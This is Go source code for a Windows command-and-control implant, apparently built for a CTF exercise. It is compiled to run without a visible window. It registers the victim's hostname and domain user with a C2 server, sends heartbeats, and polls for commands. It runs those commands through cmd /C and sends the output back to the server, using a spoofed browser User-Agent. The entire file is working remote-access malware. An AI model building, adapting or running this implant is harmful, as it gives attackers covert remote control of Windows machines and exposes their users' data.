package main

// Build desde Ubuntu (cross-compile):
//   CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build \
//     -ldflags="-s -w -H windowsgui -X main.C2URL=http://IP:8080 -X main.APIKey=CTF_API_KEY_2024" \
//     -o implant.exe .

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"os/exec"
	"os/signal"
	"runtime"
	"syscall"
	"time"
)

// Overridable at compile time via -ldflags "-X main.C2URL=... -X main.APIKey=..."
var (
	C2URL  = "http://127.0.0.1:8080"
	APIKey = "CTF_API_KEY_2024"
)

const (
	heartbeatInterval = 30 * time.Second
	pollInterval      = 5 * time.Second
	reconnectDelay    = 10 * time.Second
	cmdTimeout        = 60 * time.Second
)

// ─────────────────── Types ───────────────────

type registerReq struct {
	Hostname     string `json:"hostname"`
	OS           string `json:"os"`
	User         string `json:"user"`
	Architecture string `json:"architecture"`
}

type registerResp struct {
	SessionID string `json:"session_id"`
}

type task struct {
	ID      string `json:"id"`
	Command string `json:"command"`
}

type taskResult struct {
	TaskID string `json:"task_id"`
	Status string `json:"status"`
	Output string `json:"output,omitempty"`
	Error  string `json:"error,omitempty"`
}

// ─────────────────── HTTP ────────────────────

var httpClient = &http.Client{Timeout: 15 * time.Second}

func post(path string, body any) ([]byte, error) {
	data, _ := json.Marshal(body)
	req, err := http.NewRequest(http.MethodPost, C2URL+path, bytes.NewReader(data))
	if err != nil {
		return nil, err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-API-Key", APIKey)
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
	resp, err := httpClient.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	return io.ReadAll(resp.Body)
}

func get(path string) ([]byte, error) {
	req, err := http.NewRequest(http.MethodGet, C2URL+path, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("X-API-Key", APIKey)
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
	resp, err := httpClient.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	return io.ReadAll(resp.Body)
}

// ─────────────────── System info ─────────────────────

func gatherInfo() registerReq {
	hostname, _ := os.Hostname()

	user := os.Getenv("USERNAME")
	if user == "" {
		user = os.Getenv("USER")
	}
	if user == "" {
		user = "unknown"
	}

	// domain\user if domain joined
	domain := os.Getenv("USERDOMAIN")
	if domain != "" && domain != hostname {
		user = domain + "\\" + user
	}

	osVersion := "Windows"
	if v := os.Getenv("OS"); v != "" {
		osVersion = v
	}
	// Try to get Windows version from registry via systeminfo (best-effort)
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	out, err := exec.CommandContext(ctx, "cmd", "/C",
		"ver").Output()
	if err == nil && len(out) > 0 {
		osVersion = string(bytes.TrimSpace(out))
	}

	return registerReq{
		Hostname:     hostname,
		OS:           osVersion,
		User:         user,
		Architecture: runtime.GOARCH,
	}
}

func localIP() string {
	conn, err := net.Dial("udp", "8.8.8.8:80")
	if err != nil {
		return "unknown"
	}
	defer conn.Close()
	return conn.LocalAddr().(*net.UDPAddr).IP.String()
}

// ─────────────────── Command execution ───────────────

func executeCommand(command string) (status, output, errOutput string) {
	ctx, cancel := context.WithTimeout(context.Background(), cmdTimeout)
	defer cancel()

	cmd := exec.CommandContext(ctx, "cmd", "/C", command)
	var stdout, stderr bytes.Buffer
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr

	runErr := cmd.Run()
	out := stdout.String()
	errStr := stderr.String()

	if ctx.Err() == context.DeadlineExceeded {
		return "error", out, fmt.Sprintf("command timed out after %v", cmdTimeout)
	}
	if runErr != nil {
		return "error", out, fmt.Sprintf("%v\n%s", runErr, errStr)
	}
	return "completed", out, errStr
}

// ─────────────────── Implant ─────────────────────────

type implant struct {
	sessionID string
	quit      chan struct{}
}

func (imp *implant) register() bool {
	resp, err := post("/api/sessions/register", gatherInfo())
	if err != nil {
		return false
	}
	var r registerResp
	if err := json.Unmarshal(resp, &r); err != nil || r.SessionID == "" {
		return false
	}
	imp.sessionID = r.SessionID
	return true
}

func (imp *implant) heartbeatLoop() {
	t := time.NewTicker(heartbeatInterval)
	defer t.Stop()
	for {
		select {
		case <-imp.quit:
			return
		case <-t.C:
			post("/api/sessions/"+imp.sessionID+"/heartbeat", map[string]string{})
		}
	}
}

func (imp *implant) taskLoop() {
	t := time.NewTicker(pollInterval)
	defer t.Stop()
	for {
		select {
		case <-imp.quit:
			return
		case <-t.C:
			imp.processTasks()
		}
	}
}

func (imp *implant) processTasks() {
	body, err := get("/api/sessions/" + imp.sessionID + "/tasks")
	if err != nil {
		return
	}
	var tasks []task
	if err := json.Unmarshal(body, &tasks); err != nil || len(tasks) == 0 {
		return
	}
	for _, t := range tasks {
		post("/api/tasks/"+t.ID+"/start", map[string]string{})
		status, output, errStr := executeCommand(t.Command)
		result := taskResult{TaskID: t.ID, Status: status, Output: output}
		if errStr != "" {
			result.Error = errStr
		}
		post("/api/tasks/result", result)
	}
}

func (imp *implant) run() {
	sigs := make(chan os.Signal, 1)
	signal.Notify(sigs, syscall.SIGINT, syscall.SIGTERM)
	go func() { <-sigs; close(imp.quit) }()

	for {
		select {
		case <-imp.quit:
			return
		default:
		}
		if !imp.register() {
			select {
			case <-imp.quit:
				return
			case <-time.After(reconnectDelay):
				continue
			}
		}
		go imp.heartbeatLoop()
		imp.taskLoop()
	}
}

func main() {
	if v := os.Getenv("C2_URL"); v != "" {
		C2URL = v
	}
	if v := os.Getenv("C2_APIKEY"); v != "" {
		APIKey = v
	}
	if len(os.Args) >= 2 {
		C2URL = os.Args[1]
	}
	if len(os.Args) >= 3 {
		APIKey = os.Args[2]
	}

	imp := &implant{quit: make(chan struct{})}
	imp.run()
}
